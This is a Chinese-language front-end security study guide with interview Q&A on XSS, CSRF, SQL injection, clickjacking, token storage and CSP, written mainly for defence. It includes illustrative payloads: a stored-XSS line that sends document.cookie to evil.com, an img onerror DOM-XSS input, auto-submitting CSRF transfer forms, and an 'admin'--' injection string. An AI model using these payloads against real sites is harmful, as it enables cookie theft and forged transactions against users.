# 前端安全知识体系与面试题

## 一、XSS（跨站脚本攻击）

### 攻击原理
```
XSS：攻击者将恶意脚本注入到受信任的网页中，当用户访问时，脚本在浏览器中执行。

三种类型：
  反射型 XSS：恶意脚本在 URL 中，服务端直接返回（不持久化）
  存储型 XSS：恶意脚本存储在数据库，其他用户访问时触发（危害最大）
  DOM 型 XSS：恶意脚本通过修改 DOM 触发，不经过服务端
```

### 攻击示例
```javascript
// 存储型 XSS 示例
// 攻击者提交评论：<script>fetch('https://evil.com?cookie='+document.cookie)</script>
// 如果服务端不过滤，其他用户看到这条评论时 cookie 被盗取

// DOM 型 XSS
const name = new URLSearchParams(location.search).get('name');
document.getElementById('welcome').innerHTML = `欢迎 ${name}!`; // 危险！
// URL: ?name=<img src=x onerror="alert(document.cookie)">
```

### 防御措施
```javascript
// 1. 输出转义（HTML 实体编码）
function escapeHTML(str) {
  return String(str)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}

// 2. 使用 textContent 而非 innerHTML
element.textContent = userInput; // 安全
// element.innerHTML = userInput; // 危险

// 3. 使用 DOMPurify 净化富文本
import DOMPurify from 'dompurify';
const clean = DOMPurify.sanitize(dirtyHTML, {
  ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'a', 'p', 'br'],
  ALLOWED_ATTR: ['href', 'title'],
  ALLOW_DATA_ATTR: false,
});
element.innerHTML = clean;

// 4. CSP（内容安全策略）—— 最有效的防御
// HTTP 响应头
// Content-Security-Policy: default-src 'self'; script-src 'self' https://trusted.com; object-src 'none'

// meta 标签方式（功能有限）
// <meta http-equiv="Content-Security-Policy" content="default-src 'self'">

// 5. Cookie 设置 HttpOnly（JS 无法读取）
// Set-Cookie: token=xxx; HttpOnly; Secure; SameSite=Strict

// 6. Vue/React 默认对模板内容转义
// React: {userInput} 安全；dangerouslySetInnerHTML 危险
// Vue: {{userInput}} 安全；v-html 危险
```

---

## 二、CSRF（跨站请求伪造）

### 攻击原理
```
CSRF：攻击者诱导用户访问恶意页面，该页面向受害网站发送请求，
浏览器自动携带用户 Cookie，服务端以为是用户的合法操作。

前提条件：
  1. 用户已登录目标网站（Cookie 有效）
  2. 浏览器自动携带 Cookie
  3. 目标网站只依赖 Cookie 验证身份
```

```html
<!-- 攻击示例：用户访问了 evil.com -->
<!-- 发起 GET 请求 -->
<img src="https://bank.com/transfer?to=hacker&amount=10000">

<!-- 发起 POST 请求 -->
<form action="https://bank.com/transfer" method="POST">
  <input type="hidden" name="to" value="hacker">
  <input type="hidden" name="amount" value="10000">
</form>
<script>document.forms[0].submit();</script>
```

### 防御措施
```javascript
// 1. CSRF Token（最常用）
// 服务端生成随机 token，放在表单隐藏字段或请求头中
// 攻击者无法获取该 token（同源策略限制）

// 前端：从 meta 标签或 Cookie 中读取 token，放入请求头
const csrfToken = document.querySelector('meta[name="csrf-token"]')?.content;
axios.defaults.headers.common['X-CSRF-Token'] = csrfToken;

// 2. SameSite Cookie 属性（现代浏览器推荐）
// SameSite=Strict：跨站请求不携带 Cookie
// SameSite=Lax：跨站 GET 导航请求携带，POST/iframe/img 不携带
// Set-Cookie: token=xxx; SameSite=Strict; Secure; HttpOnly

// 3. 检查 Referer / Origin 请求头
function validateOrigin(req) {
  const origin = req.headers.origin || req.headers.referer;
  return origin?.startsWith('https://yourdomain.com');
}

// 4. 自定义请求头（如 X-Requested-With: XMLHttpRequest）
// 简单请求（form 提交）无法设置自定义头，AJAX 可以
axios.defaults.headers.common['X-Requested-With'] = 'XMLHttpRequest';
```

---

## 三、SQL 注入（前端角度）

```javascript
// 虽然 SQL 注入是后端问题，前端也需要了解
// 攻击：用户输入被拼接到 SQL 语句
// 示例：username = "admin'--"
// SQL: SELECT * FROM users WHERE username='admin'--' AND password='xxx'

// 前端防御：使用参数化查询（ORM/预处理语句）
// 不要在前端拼接 SQL（也不应该在前端执行 SQL）

// 对于 IndexedDB 等客户端存储，同样需要参数化
const transaction = db.transaction(['users'], 'readonly');
const request = transaction.objectStore('users').get(userId); // 不拼接
```

---

## 四、点击劫持（Clickjacking）

```javascript
// 攻击：在 iframe 中嵌套受害网站，透明层诱骗用户点击

// 防御1：X-Frame-Options 响应头
// X-Frame-Options: DENY        // 拒绝任何 iframe 嵌套
// X-Frame-Options: SAMEORIGIN  // 只允许同域嵌套

// 防御2：CSP frame-ancestors
// Content-Security-Policy: frame-ancestors 'none'
// Content-Security-Policy: frame-ancestors 'self' https://trusted.com

// 防御3：JS 检测（兜底）
if (window !== window.top) {
  window.top.location = window.location; // 强制跳出 iframe
}
```

---

## 五、前端鉴权方案

### JWT（JSON Web Token）
```javascript
// JWT 结构：Header.Payload.Signature（Base64URL 编码）
// Header: { alg: 'HS256', typ: 'JWT' }
// Payload: { sub: '123', name: 'Alice', iat: 1234567890, exp: 1234654290 }
// Signature: HMACSHA256(base64(header) + '.' + base64(payload), secret)

// 存储位置（各有优劣）：
// localStorage：容易被 XSS 盗取（攻击者可读取）
// sessionStorage：同上，标签页关闭清除
// HttpOnly Cookie：XSS 无法读取，但需要防 CSRF
// 内存中（最安全）：刷新页面丢失，需结合 refresh token

// 推荐方案：Access Token 存内存 + Refresh Token 存 HttpOnly Cookie
class AuthService {
  accessToken = null;
  
  async login(credentials) {
    const { accessToken } = await loginAPI(credentials);
    this.accessToken = accessToken; // 存内存
    // refresh token 由服务端通过 Set-Cookie 设置（HttpOnly）
  }
  
  getAuthHeader() {
    return this.accessToken ? { Authorization: `Bearer ${this.accessToken}` } : {};
  }
  
  async refreshToken() {
    // 浏览器自动携带 HttpOnly cookie 中的 refresh token
    const { accessToken } = await refreshTokenAPI();
    this.accessToken = accessToken;
  }
}

// axios 拦截器自动刷新 token
let isRefreshing = false;
let failedQueue = [];

axios.interceptors.response.use(null, async (error) => {
  if (error.response?.status !== 401) return Promise.reject(error);
  
  if (isRefreshing) {
    return new Promise((resolve, reject) => {
      failedQueue.push({ resolve, reject });
    }).then(() => axios(error.config));
  }
  
  isRefreshing = true;
  try {
    await auth.refreshToken();
    failedQueue.forEach(({ resolve }) => resolve());
    failedQueue = [];
    return axios(error.config);
  } catch (err) {
    failedQueue.forEach(({ reject }) => reject(err));
    auth.logout();
    return Promise.reject(err);
  } finally {
    isRefreshing = false;
  }
});
```

---

## 六、内容安全策略（CSP）详解

```
CSP 通过 HTTP 响应头或 meta 标签，告诉浏览器只加载指定来源的资源。

常用指令：
  default-src 'self'        → 默认只允许同域
  script-src 'self' 'nonce-xxx' → 只允许同域 + 带 nonce 的内联脚本
  style-src 'self' 'unsafe-inline' → 允许内联样式（不推荐）
  img-src 'self' data: https:     → 图片来源
  connect-src 'self' https://api.example.com → XHR/Fetch 来源
  frame-ancestors 'none'     → 禁止 iframe 嵌套
  upgrade-insecure-requests  → 自动将 HTTP 升级为 HTTPS
  report-uri /csp-report     → 上报违规（Reporting API）
```

---

## 七、面试题

### Q1：XSS 和 CSRF 的区别，分别如何防御？

**答：**

> **XSS（跨站脚本）**：攻击者往页面注入恶意脚本，在用户浏览器中执行，盗取 Cookie、重定向、修改 DOM 等。攻击的是**用户对网站的信任**。

> **CSRF（跨站请求伪造）**：攻击者诱导用户访问恶意页面，利用浏览器自动携带 Cookie 的机制，以用户身份发送请求。攻击的是**网站对用户的信任**。

**防御**：
- XSS：输出转义、使用安全 API（textContent）、DOMPurify 净化、CSP、HttpOnly Cookie
- CSRF：CSRF Token、SameSite Cookie、验证 Origin/Referer

---

### Q2：如何安全地存储 Token？

**答：**

> 没有完美方案，都有 trade-off：

| 位置 | XSS 风险 | CSRF 风险 | 说明 |
|------|----------|-----------|------|
| localStorage | 高（可被 JS 读取）| 低（不自动携带）| 不推荐 |
| sessionStorage | 高 | 低 | 刷新不丢失但标签页隔离 |
| Cookie（无 HttpOnly）| 高 | 高 | 不推荐 |
| Cookie（HttpOnly + SameSite=Strict）| 低（JS 不可读）| 低 | 推荐 |
| 内存（变量）| 低（XSS 能改但不能持久读取）| 低 | 刷新丢失，需配合 refresh token |

> **最佳实践**：Access Token 存内存（短期），Refresh Token 存 HttpOnly + SameSite Cookie（长期），Access Token 过期时通过静默刷新续期。

---

### Q3：说说 CSP 是什么，能防御哪些攻击？

**答：**

> CSP（内容安全策略）是浏览器的安全机制，通过 HTTP 响应头 `Content-Security-Policy` 指定哪些来源的资源可以被加载和执行。

**能防御**：
- **XSS**：禁止内联脚本（`unsafe-inline`），只允许特定来源的脚本，即使注入了代码也无法执行
- **数据注入**：`connect-src` 限制 XHR/Fetch 只能访问指定 API
- **点击劫持**：`frame-ancestors` 禁止 iframe 嵌套
- **资源劫持**：`upgrade-insecure-requests` 强制 HTTPS

```
推荐的严格 CSP：
Content-Security-Policy: 
  default-src 'self'; 
  script-src 'self' 'nonce-{random}'; 
  style-src 'self' 'nonce-{random}'; 
  img-src 'self' data: https:; 
  connect-src 'self' https://api.example.com; 
  frame-ancestors 'none'; 
  base-uri 'none';
  form-action 'self';
```
